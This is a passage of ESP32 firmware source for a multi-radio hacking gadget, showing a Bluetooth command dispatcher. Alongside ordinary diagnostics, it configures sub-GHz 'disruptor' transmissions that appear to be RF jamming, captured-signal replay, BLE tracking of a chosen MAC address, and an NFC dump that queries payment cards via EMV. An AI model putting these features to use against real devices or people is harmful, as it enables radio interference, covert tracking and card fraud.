    if (params && params->containsKey("radio2") && !(*params)["radio2"].isNull()) {
      JsonObject r2 = (*params)["radio2"].as<JsonObject>();
      float startf = 400.0f;
      if (r2.containsKey("start_freq")) startf = r2["start_freq"].as<float>();
      else if (r2.containsKey("frequency")) startf = r2["frequency"].as<float>();
      else if (r2.containsKey("freq")) startf = r2["freq"].as<float>();
      float stopf = startf;
      if (r2.containsKey("stop_freq")) stopf = r2["stop_freq"].as<float>();

      String pstr = String("LOW");
      if (r2.containsKey("power")) {
        int pi = -999;
        pi = r2["power"] | -999;
        if (pi == -999) {
          const char *ps = r2["power"];
          if (ps) pstr = String(ps);
        } else {
          if (pi <= 0) pstr = String("LOW");
          else if (pi == 1) pstr = String("MID");
          else pstr = String("MAX");
        }
      }

      disruptor_radio2_start_mhz = startf;
      disruptor_radio2_stop_mhz = stopf;
      disruptor_radio2_power = pstr;
      Serial.printf("[Disruptor] Saved Radio2 start=%.3f stop=%.3f power=%s\n", startf, stopf, pstr.c_str());
      r2ok = true;
    }

    // mark disruptor active string-wise
    if (r1ok || r2ok) {
      disruptorActive = String("yes");
      disruptor_needs_init = true;
    } else {
      disruptorActive = String("none");
    }

    // Send status response back to app
    String resp = "{\"disruptor_status\":{\"radio1\":";
    resp += r1ok ? "true" : "false";
    resp += ",\"radio2\":";
    resp += r2ok ? "true" : "false";
    resp += "}}";
    bluetooth_send_response_internal(resp.c_str());
    return;
  }
  if (key == CMD_SUBGHZ_DISRUPTOR_STOP) {
    // Stop both radios (clear active state)
    Serial.println("[Disruptor] Stop command received");
    // clear disruptor flag
    disruptorActive = String("none");
    disruptor_needs_init = true;
    // optionally clear saved configuration
    disruptor_radio1_start_mhz = disruptor_radio1_stop_mhz = 0.0f;
    disruptor_radio2_start_mhz = disruptor_radio2_stop_mhz = 0.0f;
    disruptor_radio1_power = disruptor_radio2_power = String("LOW");
    // Idle both CC1101 radios
    cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
    String resp = "{\"disruptor_status\":{\"radio1\":false,\"radio2\":false}}";
    bluetooth_send_response_internal(resp.c_str());
    return;
  }

  // Smart disruptor: save listen/disrupt settings and mark active as "smart"
  if (key == CMD_SUBGHZ_SMART_DISRUPTOR_START) {
    int duration = params ? ((*params)["duration"] | 10) : 10;
    String unit = params ? (String((const char*)((*params)["unit"] | "sec"))) : String("sec");
    int rssiFloor = params ? ((*params)["rssi_floor"] | -50) : -50;

    // freq range (defaults 423-443 MHz)
    float startMhz = 423.0f;
    float stopMhz  = 443.0f;
    if (params && params->containsKey("start_freq")) {
      float v = (*params)["start_freq"].as<float>();
      if (v > 0.0f) startMhz = v;
    }
    if (params && params->containsKey("stop_freq")) {
      float v = (*params)["stop_freq"].as<float>();
      if (v > 0.0f) stopMhz = v;
    }
    if (stopMhz < startMhz) { float t = startMhz; startMhz = stopMhz; stopMhz = t; }

    // radio power — Radio 1 only (Radio 2 mirrors Radio 1)
    String p1str = String("LOW");
    if (params && params->containsKey("radio1") && !(*params)["radio1"].isNull()) {
      JsonObject r1 = (*params)["radio1"].as<JsonObject>();
      int pi = r1["power"] | -999;
      if (pi == -999) {
        const char *ps = r1["power"];
        if (ps) p1str = String(ps);
      } else {
        if (pi <= 0) p1str = String("LOW"); else if (pi == 1) p1str = String("MID"); else p1str = String("MAX");
      }
    }
    String p2str = p1str; // Radio 2 mirrors Radio 1 power

    // save
    smart_disruptor_duration = duration;
    smart_disruptor_unit = unit;
    smart_disruptor_rssi_floor = rssiFloor;
    smart_disruptor_radio1_power = p1str;
    smart_disruptor_radio2_power = p2str;
    smart_disruptor_start_mhz = startMhz;
    smart_disruptor_stop_mhz  = stopMhz;

    // Load previously saved best freq from NVS (0 = first run)
    smart_disruptor_best_freq = prefs.getFloat("sd_best_freq", 0.0f);
    Serial.printf("[SmartDisruptor] Saved duration=%d %s rssi_floor=%d range=%.1f-%.1f p1=%s p2=%s best_freq=%.1f\n",
                  duration, unit.c_str(), rssiFloor, startMhz, stopMhz, p1str.c_str(), p2str.c_str(), smart_disruptor_best_freq);

    disruptorActive = String("smart");
    smart_disruptor_needs_init = true;

    bool firstRun = (smart_disruptor_best_freq <= 0.0f);
    String resp = "{\"smart_disruptor_status\":{\"active\":true,\"first_run\":";
    resp += firstRun ? "true" : "false";
    resp += ",\"saved_freq\":";
    resp += String(smart_disruptor_best_freq, 1);
    resp += "}}";
    bluetooth_send_response_internal(resp.c_str());
    return;
  }
  if (key == CMD_SUBGHZ_SMART_DISRUPTOR_STOP) {
    Serial.println("[SmartDisruptor] Stop command received");
    disruptorActive = String("none");
    smart_disruptor_needs_init = false;
    smart_disruptor_duration = 0;
    smart_disruptor_unit = String("sec");
    smart_disruptor_rssi_floor = -999;
    smart_disruptor_start_mhz = 423.0f;
    smart_disruptor_stop_mhz  = 443.0f;
    smart_disruptor_best_freq = 0.0f;
    // NOTE: we do NOT clear the NVS key here so the saved freq persists
    // across stop/start cycles. Only a full reset clears it.
    smart_disruptor_radio1_power = smart_disruptor_radio2_power = String("LOW");
    String resp = "{\"smart_disruptor_status\":{\"active\":false}}";
    bluetooth_send_response_internal(resp.c_str());
    return;
  }

  // Oscilloscope / ADC
  if (key == CMD_OSCILLOSCOPE_START) { start_scan_for_key(String(CMD_OSCILLOSCOPE_START), params); return; }
  if (key == CMD_OSCILLOSCOPE_STOP)  { stop_scan_for_key(String(CMD_OSCILLOSCOPE_STOP)); return; }

  // I2C scanner
  if (key == CMD_I2C_SCAN_ONCE)  { i2cScan(); bluetooth_send_response_internal("i2c.scan:done"); return; }
  if (key == CMD_I2C_SCAN_START) { start_scan_for_key(String(CMD_I2C_SCAN_START), params); return; }
  if (key == CMD_I2C_SCAN_STOP)  { stop_scan_for_key(String(CMD_I2C_SCAN_STOP)); return; }

  // NFC polling
  if (key == CMD_NFC_POLL_START) { start_scan_for_key(String(CMD_NFC_POLL_START), params); return; }
  if (key == CMD_NFC_POLL_STOP)  { stop_scan_for_key(String(CMD_NFC_POLL_STOP)); return; }

  // Sensor streaming
  if (key == CMD_SENSOR_STREAM_START) { start_scan_for_key(String(CMD_SENSOR_STREAM_START), params); return; }
  if (key == CMD_SENSOR_STREAM_STOP)  { stop_scan_for_key(String(CMD_SENSOR_STREAM_STOP)); return; }

  // Cellular / NoModem LTE SDR cell-scan (real on-device radio arbiter + cycle scheduler)
  if (key == CMD_CELL_SCAN_START) {
    String scope = "all";
    int bands[12] = {0};
    int numBands = 0;
    int windowS = 30;
    bool cycle = false;
    int gapS = 0;
    if (params) {
      if (params->containsKey("scope")) scope = (*params)["scope"].as<String>();
      if (params->containsKey("window_s")) windowS = (*params)["window_s"].as<int>();
      if (params->containsKey("cycle")) cycle = (*params)["cycle"].as<bool>();
      if (params->containsKey("gap_s")) gapS = (*params)["gap_s"].as<int>();
      if (params->containsKey("bands") && (*params)["bands"].is<JsonArray>()) {
        for (JsonVariant v : (*params)["bands"].as<JsonArray>()) {
          if (numBands < 12) bands[numBands++] = v.as<int>();
        }
      }
    }
    String err;
    if (!sdr_scan_start(scope, bands, numBands, windowS, cycle, gapS, err)) {
      bluetooth_send_response_internal(String("{\"cell_scan\":{\"started\":false,\"error\":\"") + err + "\"}}");
      return;
    }
    bluetooth_send_response_internal(String("{\"cell_scan\":{\"started\":true,\"scope\":\"") + scope + "\",\"window_s\":" + String(windowS) + ",\"cycle\":" + (cycle ? "true" : "false") + "}}");
    return;
  }
  if (key == CMD_CELL_SCAN_STOP) {
    sdr_scan_stop();
    bluetooth_send_response_internal("{\"cell_scan\":{\"stopping\":true}}");
    return;
  }
  if (key == CMD_CELL_SCAN_CONFIG) {
    String scope = "all";
    int bands[12] = {0};
    int numBands = 0;
    int windowS = 30;
    if (params) {
      if (params->containsKey("scope")) scope = (*params)["scope"].as<String>();
      if (params->containsKey("window_s")) windowS = (*params)["window_s"].as<int>();
      if (params->containsKey("bands") && (*params)["bands"].is<JsonArray>()) {
        for (JsonVariant v : (*params)["bands"].as<JsonArray>()) {
          if (numBands < 12) bands[numBands++] = v.as<int>();
        }
      }
    }
    String err;
    if (!sdr_scan_save_config(scope, bands, numBands, windowS, err)) {
      bluetooth_send_response_internal(String("{\"cell_scan_config\":{\"saved\":false,\"error\":\"") + err + "\"}}");
      return;
    }
    bluetooth_send_response_internal("{\"cell_scan_config\":{\"saved\":true}}");
    return;
  }
  if (key == CMD_CELL_SCAN_STATUS) {
    bluetooth_send_response_internal(sdr_scan_status_json());
    return;
  }
  if (key == CMD_CELL_UPLINK_SCAN) {
    int band = 30;
    if (params && params->containsKey("band")) band = (*params)["band"].as<int>();
    String err;
    if (!sdr_uplink_start(band, err)) {
      bluetooth_send_response_internal(String("{\"uplink_sweep\":{\"started\":false,\"error\":\"") + err + "\"}}");
      return;
    }
    bluetooth_send_response_internal(String("{\"uplink_sweep\":{\"started\":true,\"band\":") + String(band) + "}}");
    return;
  }
  if (key == CMD_SPECTRUM_START) {
    uint32_t f_start = 2400, f_stop = 2484, step = 4;
    if (params) {
      if (params->containsKey("f_start")) f_start = (*params)["f_start"].as<uint32_t>();
      if (params->containsKey("f_stop")) f_stop = (*params)["f_stop"].as<uint32_t>();
      if (params->containsKey("step")) step = (*params)["step"].as<uint32_t>();
    }
    String err;
    if (!sdr_spectrum_start(f_start, f_stop, step, err)) {
      bluetooth_send_response_internal(String("{\"spectrum_summary\":{\"started\":false,\"error\":\"") + err + "\"}}");
      return;
    }
    bluetooth_send_response_internal("{\"spectrum_summary\":{\"started\":true}}");
    return;
  }
  if (key == CMD_SPECTRUM_STOP) {
    sdr_scan_stop();
    bluetooth_send_response_internal("{\"spectrum_summary\":{\"stopping\":true}}");
    return;
  }
  if (key == CMD_CELL_SELFTEST) {
    sdr_run_selftest();
    bluetooth_send_response_internal("{\"cell_selftest\":{\"started\":true}}");
    return;
  }
  if (key == CMD_CELL_XTAL_GET) {
    bluetooth_send_response_internal(sdr_xtal_json());
    return;
  }
  if (key == CMD_CELL_LOCK_START) {
    float mhz = params && params->containsKey("mhz") ? (*params)["mhz"].as<float>() : 2354.9f;
    int winS = params && params->containsKey("window_s") ? (*params)["window_s"].as<int>() : 20;
    String err;
    if (!sdr_lock_start(mhz, winS, err)) {
      bluetooth_send_response_internal(String("{\"cell_lock\":{\"started\":false,\"error\":\"") + err + "\"}}");
      return;
    }
    bluetooth_send_response_internal(String("{\"cell_lock\":{\"started\":true,\"mhz\":") + String(mhz, 1) + "}}");
    return;
  }
  if (key == CMD_CELL_LOCK_STOP) {
    sdr_scan_stop();
    bluetooth_send_response_internal("{\"cell_lock\":{\"stopping\":true}}");
    return;
  }
  if (key == CMD_TX_POWER_GET) {
    bluetooth_send_response_internal(tx_power_get_json());
    return;
  }
  if (key == CMD_TX_POWER_SET) {
    if (!params || !params->containsKey("radio") || !params->containsKey("value")) {
      bluetooth_send_response_internal("{\"ok\":false,\"err\":\"invalid_param\",\"field\":\"radio/value\",\"reason\":\"required\"}");
      return;
    }
    String radio = (*params)["radio"].as<String>();
    int val = (*params)["value"].as<int>();
    String err, resp;
    if (!tx_power_set(radio, val, err, resp)) {
      bluetooth_send_response_internal(String("{\"ok\":false,\"err\":\"invalid_param\",\"field\":\"value\",\"reason\":\"") + err + "\"}");
      return;
    }
    bluetooth_send_response_internal(resp);
    return;
  }

  // SD / FFat Storage & Files
  if (key == CMD_SD_INFO)   { sdinfo_readStats(); return; }
  if (key == CMD_FILES_LIST) {
    bool mounted = ensureStorageMounted();
    String dirPath = (params && params->containsKey("path")) ? (*params)["path"].as<String>() : String("/");
    if (!dirPath.startsWith("/")) dirPath = "/" + dirPath;
    JsonDocument doc;
    JsonObject f = doc["files_list"].to<JsonObject>();
    f["path"] = dirPath;
    f["mounted"] = mounted;
    JsonArray arr = f["entries"].to<JsonArray>();
    if (mounted) {
      File root = FFat.open(dirPath);
      if (root && root.isDirectory()) {
        File entry = root.openNextFile();
        int cnt = 0;
        while (entry && cnt < 12) {
          JsonObject e = arr.add<JsonObject>();
          e["name"] = String(entry.name());
          e["size"] = (unsigned long)entry.size();
          e["dir"]  = entry.isDirectory();
          entry = root.openNextFile();
          cnt++;
        }
      }
    }
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  // IR receive (real IrReceiver polling) & transmit
  if (key == CMD_IR_RECV_START) {
    IrReceiver.resume();
    start_active_scan_internal(SCAN_SENSOR_STREAM, [](){
      if (IrReceiver.decode()) {
        JsonDocument doc;
        JsonObject ir = doc["ir_signal"].to<JsonObject>();
        ir["proto"] = (int)IrReceiver.decodedIRData.protocol;
        ir["addr"]  = IrReceiver.decodedIRData.address;
        ir["cmd"]   = IrReceiver.decodedIRData.command;
        ir["raw"]   = (unsigned long)IrReceiver.decodedIRData.decodedRawData;
        String out; serializeJson(doc, out);
        notifyStatus(out.c_str());
        IrReceiver.resume();
      }
    }, 150, "ir_recv");
    bluetooth_send_response_internal("ir.recv:started");
    return;
  }
  if (key == CMD_IR_RECV_STOP)  { stop_active_scan_internal(); bluetooth_send_response_internal("ir.recv:stopped"); return; }
  if (key == CMD_IR_SEND) {
    uint16_t addr = params ? ((*params)["addr"] | 0x00) : 0x00;
    uint8_t  cmd  = params ? ((*params)["cmd"]  | 0x42) : 0x42;
    String proto  = params && params->containsKey("proto") ? (*params)["proto"].as<String>() : String("NEC");
    if (proto.equalsIgnoreCase("Samsung")) IrSender.sendSamsung(addr, cmd, 1);
    else if (proto.equalsIgnoreCase("Sony")) IrSender.sendSony(addr, cmd, 2);
    else IrSender.sendNEC(addr, cmd, 0);
    bluetooth_send_response_internal("{\"ir_send\":{\"ok\":true}}");
    return;
  }
  if (key == CMD_IR_UNIVERSAL) {
    String preset = params && params->containsKey("preset") ? (*params)["preset"].as<String>() : String("tv_power");
    if (preset == "tv_power") {
      IrSender.sendNEC(0x04, 0x08, 0); delay(40);
      IrSender.sendSamsung(0x0707, 0x02, 1); delay(40);
      IrSender.sendSony(0x01, 0x15, 2);
    } else if (preset == "tv_mute") {
      IrSender.sendNEC(0x04, 0x09, 0); delay(40);
      IrSender.sendSamsung(0x0707, 0x0F, 1);
    } else {
      IrSender.sendNEC(0x04, 0x02, 0); // vol+
    }
    bluetooth_send_response_internal("{\"ir_universal\":{\"ok\":true}}");
    return;
  }

  // NFC Write (NTAG2xx page 4..7 text write via PN532)
  if (key == CMD_NFC_WRITE) {
    String text = params && params->containsKey("text") ? (*params)["text"].as<String>() : String("SharkOS");
    digitalWrite(CC1101_1_CS, HIGH);
    digitalWrite(CSN1_PIN, HIGH);
    uint8_t uid[7]; uint8_t uidLen = 0;
    bool ok = false;
    if (nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLen, 1500)) {
      uint8_t pageBuf[4] = {0, 0, 0, 0};
      for (int i = 0; i < 4 && i < (int)text.length(); i++) pageBuf[i] = (uint8_t)text[i];
      ok = nfc.ntag2xx_WritePage(4, pageBuf);
    }
    digitalWrite(PN532SS_PIN, HIGH);
    bluetooth_send_response_internal(ok ? "{\"nfc_write\":{\"ok\":true}}" : "{\"nfc_write\":{\"ok\":false,\"err\":\"no_tag_or_write_fail\"}}");
    return;
  }

  // Signal Generator / Wave Creator (PWM tone on WAVE_OUT_PIN GPIO 47)
  if (key == CMD_WAVE_START) {
    uint32_t freqHz = params ? ((*params)["freq_hz"] | 1000) : 1000;
    if (freqHz < 50) freqHz = 50;
    if (freqHz > 40000) freqHz = 40000;
    ledcAttach(WAVE_OUT_PIN, freqHz, 8);
    ledcWrite(WAVE_OUT_PIN, 128); // 50% duty square wave
    String out = String("{\"wave\":{\"active\":true,\"freq_hz\":") + String(freqHz) + "}}";
    bluetooth_send_response_internal(out);
    return;
  }
  if (key == CMD_WAVE_STOP) {
    ledcWrite(WAVE_OUT_PIN, 0);
    ledcDetach(WAVE_OUT_PIN);
    bluetooth_send_response_internal("{\"wave\":{\"active\":false}}");
    return;
  }

  // GPIO / Button pin snapshot
  if (key == CMD_GPIO_READ) {
    JsonDocument doc;
    JsonObject g = doc["gpio_read"].to<JsonObject>();
    g["adc_gpio3"] = analogRead(ANALOG_PIN);
    g["ir_rx_gpio39"] = digitalRead(irrecivepin);
    g["gdo0_r1"] = digitalRead(CC1101_1_GDO0);
    g["gdo0_r2"] = digitalRead(CC1101_2_GDO0);
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  // System Info & Remote Restart
  if (key == CMD_SYS_INFO) {
    JsonDocument doc;
    JsonObject s = doc["sys_info"].to<JsonObject>();
    s["chip"]       = ESP.getChipModel();
    s["freq_mhz"]   = ESP.getCpuFreqMHz();
    s["heap_free"]  = ESP.getFreeHeap();
    s["heap_total"] = ESP.getHeapSize();
    s["psram_free"] = ESP.getFreePsram();
    s["flash_mb"]   = (int)(ESP.getFlashChipSize() / (1024 * 1024));
    s["uptime_s"]   = (unsigned long)(millis() / 1000);
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }
  if (key == CMD_SYS_STOP) {
    coaxBeaconStop();
    stop_active_scan_internal();
    scanningRadio = false;
    disruptorActive = String("none");
    if (g_bleEmulating) ble_emulate_stop();
    ledcWrite(WAVE_OUT_PIN, 0);
    ledcDetach(WAVE_OUT_PIN);
    cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
    bluetooth_send_response_internal("{\"sys_stop\":true}");
    return;
  }
  if (key == CMD_SYS_RESTART) {
    coaxBeaconStop();
    stop_active_scan_internal();
    scanningRadio = false;
    disruptorActive = String("none");
    esp_wifi_set_promiscuous(false);
    bluetooth_send_response_internal("{\"sys_restart\":true}");
    delay(350);
    ESP.restart();
    return;
  }

  // Convenience / control
  if (key == CMD_LIST_PAIRED_DEVICES) { bluetooth_send_response_internal("list.paired.devices:[]"); return; }
  if (key == CMD_BATTERY_INFO) { JsonDocument jb; jb["battery"] = batteryPercent; String s; serializeJson(jb,s); bluetooth_send_response_internal(s); return; }
  if (key == CMD_STATUS_INFO) { send_status_snapshot_protobuf(); bluetooth_send_response_internal("status.info:ok"); return; }
  if (key == CMD_DEVICE_STATUS) {
    String statusJson = getRadioStatusJson();
    Serial.printf("[DeviceStatus] %s\n", statusJson.c_str());
    bluetooth_send_response_internal(statusJson);
    return;
  }
  if (key == CMD_DIAG_RUN) {
    coaxBeaconStop();
    String diagJson = hwDiagRunAll(false);
    bluetooth_send_response_internal(diagJson);
    return;
  }
  if (key == CMD_COAX_BEACON_START || key == CMD_COAX_BEACON_CONFIG) {
    stop_active_scan_internal();
    scanningRadio = false;
    disruptorActive = String("none");
    int radio = g_coaxRadio;
    float freqMhz = g_coaxFreqMhz;
    int powerDbm = g_coaxPowerDbm;
    uint16_t onMs = g_coaxOnMs;
    uint16_t offMs = g_coaxOffMs;
    if (params) {
      if (params->containsKey("radio")) radio = (*params)["radio"].as<int>();
      if (params->containsKey("frequency_mhz")) freqMhz = (*params)["frequency_mhz"].as<float>();
      else if (params->containsKey("freq_mhz")) freqMhz = (*params)["freq_mhz"].as<float>();
      if (params->containsKey("power_dbm")) powerDbm = (*params)["power_dbm"].as<int>();
      if (params->containsKey("on_ms")) onMs = (*params)["on_ms"].as<uint16_t>();
      if (params->containsKey("off_ms")) offMs = (*params)["off_ms"].as<uint16_t>();
    }
    coaxBeaconStart(radio, freqMhz, powerDbm, onMs, offMs);
    bluetooth_send_response_internal(coaxBeaconStatusJson());
    return;
  }
  if (key == CMD_COAX_BEACON_STOP) {
    coaxBeaconStop();
    bluetooth_send_response_internal(coaxBeaconStatusJson());
    return;
  }
  if (key == CMD_COAX_BEACON_STATUS) {
    bluetooth_send_response_internal(coaxBeaconStatusJson());
    return;
  }
  // ── SDR TX interlock-guarded commands (@sdr-tx-command-contract) ───────
  if (key == CMD_SDR_TX_STATUS) {
    bluetooth_send_response_internal(sdr_tx_interlock_status_json());
    return;
  }
  if (key == CMD_SDR_TX_DISARM) {
    sdr_tx_interlock_disarm("cmd_disarm");
    bluetooth_send_response_internal(sdr_tx_interlock_status_json());
    return;
  }
  if (key == CMD_SDR_TX_STOP) {
    sdr_tx_abort();
    bluetooth_send_response_internal(sdr_tx_interlock_status_json());
    return;
  }
  if (key == CMD_SDR_TX_ARM) {
    String token = params ? String((const char*)((*params)["token"] | "")) : String("");
    float allow[kSdrTxMaxAllowlist];
    int count = 0;
    if (params && params->containsKey("freq_allow")) {
      JsonArray arr = (*params)["freq_allow"].as<JsonArray>();
      for (JsonVariant v : arr) {
        if (count >= kSdrTxMaxAllowlist) break;
        allow[count++] = v.as<float>();
      }
    }
    String err;
    bool ok = sdr_tx_interlock_arm(token, allow, count, err);
    if (ok) {
      bluetooth_send_response_internal(sdr_tx_interlock_status_json());
    } else {
      bluetooth_send_response_internal(String("{\"sdr_tx_error\":\"") + err + "\"}");
    }
    return;
  }
  if (key == CMD_SDR_TX_TONE || key == CMD_SDR_TX_REPLAY) {
    const char *kind = (key == CMD_SDR_TX_TONE) ? "tone" : "replay";
    float freq = params ? ((*params)["freq"] | 0.0f) : 0.0f;
    int power = params ? ((*params)["power"] | 0) : 0;
    int durS = params ? ((*params)["duration_s"] | 0) : 0;
    if (key == CMD_SDR_TX_REPLAY && (!params || !params->containsKey("capture_id"))) {
      bluetooth_send_response_internal("{\"sdr_tx_error\":\"missing_capture_id\"}");
      return;
    }
    String err;
    bool ok = sdr_tx_window_request(kind, freq, power, durS, err);
    if (ok) {
      bluetooth_send_response_internal(sdr_tx_interlock_status_json());
    } else {
      bluetooth_send_response_internal(String("{\"sdr_tx_error\":\"") + err + "\"}");
    }
    return;
  }
  if (key == CMD_DIAG_GET) {
    String diagJson = g_bootDiagJson.length() ? g_bootDiagJson : hwDiagBuildJson();
    bluetooth_send_response_internal(diagJson);
    return;
  }
  if (key == CMD_STATUS_REPORT_START) { start_scan_for_key(String(CMD_STATUS_REPORT_START), params); return; }
  if (key == CMD_STATUS_REPORT_STOP)  { stop_scan_for_key(String(CMD_STATUS_REPORT_STOP)); return; }

  // ── WiFi + MQTT config (wifi.mqtt.config) ──────────────────────────────
  // Params: { ssid, wifi_password, mqtt_host, mqtt_port, mqtt_username, mqtt_password }
  if (key == CMD_WIFI_MQTT_CONFIG) {
    String ssid, wpwd, mhost, muser, mpwd;
    int mport = 1883;
    if (params) {
      if (params->containsKey("ssid"))           ssid  = (*params)["ssid"].as<String>();
      if (params->containsKey("wifi_password"))   wpwd  = (*params)["wifi_password"].as<String>();
      if (params->containsKey("mqtt_host"))       mhost = (*params)["mqtt_host"].as<String>();
      if (params->containsKey("mqtt_port"))       mport = (*params)["mqtt_port"].as<int>();
      if (params->containsKey("mqtt_username"))   muser = (*params)["mqtt_username"].as<String>();
      if (params->containsKey("mqtt_password"))   mpwd  = (*params)["mqtt_password"].as<String>();
    }
    wifiMqttConfig(ssid, wpwd, mhost, mport, muser, mpwd);
    bluetooth_send_response_internal("wifi.mqtt.config:ok");
    return;
  }

  // ── BLE GATT Explorer (ble.gatt.explore) ────────────────────────────────
  if (key == CMD_BLE_GATT_EXPLORE) {
    String mac = (params && params->containsKey("mac")) ? (*params)["mac"].as<String>() : String("");
    mac.trim();
    JsonDocument doc;
    JsonObject g = doc["gatt_explore"].to<JsonObject>();
    g["mac"] = mac;
    if (mac.length() < 12) {
      g["ok"] = false;
      g["err"] = "missing_mac";
    } else {
      BLEClient client = BLE.createClient();
      if (!client) {
        g["ok"] = false;
        g["err"] = "no_ble_client";
      } else {
        uint8_t rawMac[6];
        int parsed = 0;
        int hi = -1;
        for (size_t i = 0; i < mac.length() && parsed < 6; ++i) {
          char c = mac.charAt(i);
          int v = -1;
          if (c >= '0' && c <= '9') v = c - '0';
          else if (c >= 'a' && c <= 'f') v = 10 + (c - 'a');
          else if (c >= 'A' && c <= 'F') v = 10 + (c - 'A');
          else continue;
          if (hi < 0) hi = v;
          else { rawMac[5 - parsed++] = (uint8_t)((hi << 4) | v); hi = -1; }
        }
        if (parsed != 6) {
          g["ok"] = false;
          g["err"] = "invalid_mac";
        } else {
          BTAddress pubAddr(rawMac, BTAddress::Type::Public);
          BTAddress rndAddr(rawMac, BTAddress::Type::Random);
          BTStatus st = client.connect(pubAddr, 4000);
          if (st != BTStatus::OK) {
            st = client.connect(rndAddr, 4000);
          }
          if (st != BTStatus::OK || !client.isConnected()) {
            g["ok"] = false;
            g["err"] = "connect_failed";
            g["status"] = static_cast<int>(st);
          } else {
            client.discoverServices();
            auto svcs = client.getServices();
            JsonArray svcArr = g["services"].to<JsonArray>();
            size_t totalChars = 0;
            for (auto &svc : svcs) {
              if (!svc) continue;
              JsonObject so = svcArr.add<JsonObject>();
              so["uuid"] = svc.getUUID().toString();
              JsonArray chArr = so["chars"].to<JsonArray>();
              auto chars = svc.getCharacteristics();
              for (auto &ch : chars) {
                if (!ch) continue;
                totalChars++;
                String props;
                if (ch.canRead()) props += "R";
                if (ch.canWrite()) props += "W";
                if (ch.canWriteNoResponse()) props += "n";
                if (ch.canNotify()) props += "N";
                if (ch.canIndicate()) props += "I";
                JsonObject co = chArr.add<JsonObject>();
                co["u"] = ch.getUUID().toString();
                co["p"] = props;
                if (measureJson(doc) > 410) break;
              }
              if (measureJson(doc) > 410) break;
            }
            g["ok"] = true;
            g["svc_cnt"] = (int)svcs.size();
            g["char_cnt"] = (int)totalChars;
            client.disconnect();
          }
        }
      }
      if (!anyConnected && g_activeTransport != XPORT_WIFI) {
        BLE.startAdvertising();
      }
    }
    String out; serializeJson(doc, out);
    bluetooth_send_response_internal(out);
    return;
  }

  // ── BLE Tag Geiger / Radar Tracker (ble.track.start / stop) ─────────────
  if (key == CMD_BLE_TRACK_START) {
    static String s_trackMac = "";
    s_trackMac = (params && params->containsKey("mac")) ? (*params)["mac"].as<String>() : String("");
    s_trackMac.trim();
    s_trackMac.toLowerCase();
    start_active_scan_internal(SCAN_BLE, [](){
      blescanner_ensure_init();
      blescanner_devices.clear();
      BLEScan sc = blescanner_pBLEScan ? blescanner_pBLEScan : BLE.getScan();
      if (sc) {
        sc.setActiveScan(false);
        sc.setInterval(60);
        sc.setWindow(55);
        sc.start(1000);   // v4: duration in ms, non-blocking
        sc.clearResults();
      }
      bool seen = false;
      int bestRssi = -120;
      String devName = "";
      for (size_t i = 0; i < blescanner_devices.size(); i++) {
        String a = blescanner_devices[i].address;
        a.toLowerCase();
        if (s_trackMac.length() == 0 || a == s_trackMac) {
          if (blescanner_devices[i].rssi > bestRssi) {
            bestRssi = blescanner_devices[i].rssi;
            devName = blescanner_devices[i].name;
            seen = true;
          }
        }
      }
      JsonDocument doc;
      JsonObject bt = doc["ble_track"].to<JsonObject>();
      bt["mac"] = s_trackMac;
      bt["seen"] = seen;
      bt["rssi"] = bestRssi;
      if (devName.length() > 0) bt["name"] = devName;
      bt["ts"] = millis();
      String out; serializeJson(doc, out);
      notifyStatus(out.c_str());
    }, 1150, "ble_track");
    bluetooth_send_response_internal("ble.track:started");
    return;
  }
  if (key == CMD_BLE_TRACK_STOP) {
    stop_active_scan_internal();
    bluetooth_send_response_internal("{\"ble_track\":{\"active\":false}}");
    return;
  }

  // ── Sub-GHz Auto-Lock Frequency Analyzer (subghz.autolock.start / stop) ──
  if (key == CMD_SUBGHZ_AUTOLOCK_START) {
    static int s_alThresh = -75;
    s_alThresh = params ? ((*params)["thresh_dbm"] | -75) : -75;
    scanningRadio = true;
    start_active_scan_internal(SCAN_SUBGHZ, [](){
      if (!scanningRadio) return;
      subghzAutolockStep(s_alThresh);
    }, 280, "subghz_autolock");
    bluetooth_send_response_internal("subghz.autolock:started");
    return;
  }
  if (key == CMD_SUBGHZ_AUTOLOCK_STOP) {
    scanningRadio = false;
    stop_active_scan_internal();
    bluetooth_send_response_internal("{\"autolock\":{\"active\":false}}");
    return;
  }

  // ── NFC Deep Dump & EMV Inspector (nfc.dump) ─────────────────────────────
  if (key == CMD_NFC_DUMP) {
    digitalWrite(CC1101_1_CS, HIGH);
    digitalWrite(CSN1_PIN, HIGH);
    nfc.SAMConfig();
    uint8_t uid[7]; uint8_t uidLen = 0;
    JsonDocument doc;
    JsonObject nd = doc["nfc_dump"].to<JsonObject>();
    bool found = nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLen, 1600);
    if (!found) {
      uint8_t ecp[] = { 0x42, 0x6A, 0x02, 0xC8, 0x01, 0x00, 0x03, 0x00, 0x02, 0x00, 0x00, 0x00 };
      nfc.sendCommandCheckAck(ecp, sizeof(ecp), 30);
      delay(25);
      found = nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLen, 500);
    }
    if (!found) {
      nd["ok"] = false;
      nd["err"] = "no_tag_in_field";
    } else {
      nd["ok"] = true;
      String uidHex = "";
      for (uint8_t i = 0; i < uidLen && i < 7; i++) {
        char hx[3]; snprintf(hx, sizeof(hx), "%02X", uid[i]); uidHex += hx;
      }
      nd["uid"] = uidHex;

      // 1) Try EMV PPSE (2PAY.SYS.DDF01) + AID select
      uint8_t ppse[] = {
        0x00, 0xA4, 0x04, 0x00, 0x0E,
        0x32, 0x50, 0x41, 0x59, 0x2E, 0x53, 0x59, 0x53, 0x2E, 0x44, 0x44, 0x46, 0x30, 0x31, 0x00
      };
      uint8_t resp[96]; uint8_t rLen = sizeof(resp);
      bool isEmv = nfc.inDataExchange(ppse, sizeof(ppse), resp, &rLen) && rLen >= 2;
      if (isEmv) {
        nd["kind"] = "EMV/Payment";
        JsonObject emv = nd["emv"].to<JsonObject>();
        String ppseHex = "";
        for (uint8_t i = 0; i < rLen && i < 48; i++) {
          char hx[3]; snprintf(hx, sizeof(hx), "%02X", resp[i]); ppseHex += hx;
        }
